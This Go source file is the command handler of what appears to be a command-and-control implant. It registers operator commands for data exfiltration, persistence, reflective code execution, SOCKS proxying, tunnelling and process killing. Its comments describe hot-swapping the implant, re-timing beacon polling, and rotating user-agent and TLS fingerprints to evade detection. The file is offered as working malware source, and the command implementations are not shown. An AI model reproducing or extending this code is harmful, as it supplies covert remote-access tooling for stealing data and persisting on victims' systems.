package command

import (
	"context"

	"internal/sync-mesh/pkg/logger"
	"internal/sync-mesh/pkg/node"
	"internal/sync-mesh/pkg/protocol"
)

// ResponseCallback is called when a response is ready to be sent.
// Parameters: source peer ID, payload, originating command ID
type ResponseCallback func(source, payload, cmdID string)

type Handler struct {
	node             *node.Node
	executor         *Executor
	protocol         *protocol.Protocol
	responseCallback ResponseCallback
}

func NewHandler(n *node.Node) *Handler {
	fh := NewFileHandler(n)
	executor := NewExecutor()

	// Register file transfer commands
	executor.Register(NewDownloadCommand(fh))
	executor.Register(NewUploadCommand(fh))

	// Register built-in commands
	executor.Register(NewPwdCommand())
	executor.Register(NewCdCommand())
	executor.Register(NewLsCommand())
	executor.Register(NewInfoCommand())
	executor.Register(NewHashCommand())
	executor.Register(NewEnvCommand())
	executor.Register(NewPsCommand())
	executor.Register(NewTunnelCommand())
	executor.Register(NewLsJsonCommand())
	executor.Register(NewPeekCommand())
	executor.Register(NewMkdirCommand())
	executor.Register(NewKillCommand())
	executor.Register(NewPurgeCommand())
	executor.Register(NewScanCommand())
	executor.Register(NewGatekeeperCommand())
	executor.Register(NewRunCommand())
	executor.Register(NewRunReflCommand())
	executor.Register(NewPersistCommand())
	executor.Register(NewBootstageCommand())
	executor.Register(NewSocksCommand(n))
	executor.Register(NewForwardCommand(n))
	executor.Register(NewExfilCommand(n))

	// Module I: Runtime-Morphing — verify + hot-swap this implant with a signed variant
	executor.Register(NewMorphCommand())

	// Runtime beacon re-timing — mesh-push the polling cadence to a running agent
	executor.Register(NewRetimeCommand())

	// Runtime HTTP-identity hot-swap — mesh-push UA/uTLS-hello/headers to a running agent
	executor.Register(NewReidentCommand())

	// Gated capability groups (build-tag scoped; stubs when compiled out).
	// See docs/BUILD_PROFILES_BLUEPRINT.md and pkg/command/handler_caps.go.
	registerOptional(executor, n, fh)

	return &Handler{
		node:     n,
		executor: executor,
	}
}

func (h *Handler) Executor() *Executor {
	return h.executor
}

func (h *Handler) SetProtocol(p *protocol.Protocol) {
	h.protocol = p
}

// SetResponseCallback sets a callback for when responses are received
func (h *Handler) SetResponseCallback(cb ResponseCallback) {
	h.responseCallback = cb
}

func (h *Handler) Handle(msg *protocol.Message) error {
	if msg.Type == protocol.MsgTypeResponse {
		logger.Debug("Response from: %s (cmd: %s)", msg.Source, msg.CmdID)
		// Forward response to callback (for controller) with command ID
		if h.responseCallback != nil {
			h.responseCallback(msg.Source, msg.Payload, msg.CmdID)
		}
		return nil
	}

	logger.Debug("Executing: %s", msg.Payload)

	// Inject the operator's peer ID into the context so the command knows who to stream files to
	ctx := context.WithValue(context.Background(), "source_peer", msg.Source)
	ctx = context.WithValue(ctx, "target_peer", msg.Target)
	ctx = context.WithValue(ctx, "progress_callback", func(payload string) {
		if h.protocol != nil {
			h.protocol.SendResponse(msg.Source, payload)
		}
	})
	output, err := h.executor.Execute(ctx, msg.Payload)
	if err != nil {
		logger.Debug("Error: %v", err)
		// Still reply — carrying the originating command ID — so the operator's
		// WaitAsync returns the error promptly instead of blocking until timeout.
		// Without this, any command that errors (missing file, bad path, …) leaves
		// the caller hanging for the full timeout. Mirrors the polling/LoTS paths'
		// "error: <msg>" convention.
		if h.protocol != nil {
			h.protocol.SendResponseWithCmdID(msg.Source, ErrorReplyPrefix+err.Error(), msg.ID)
		}
		return err
	}

	if h.protocol != nil {
		// Send response with the originating command's ID for correlation
		h.protocol.SendResponseWithCmdID(msg.Source, output, msg.ID)
	}
	return nil
}
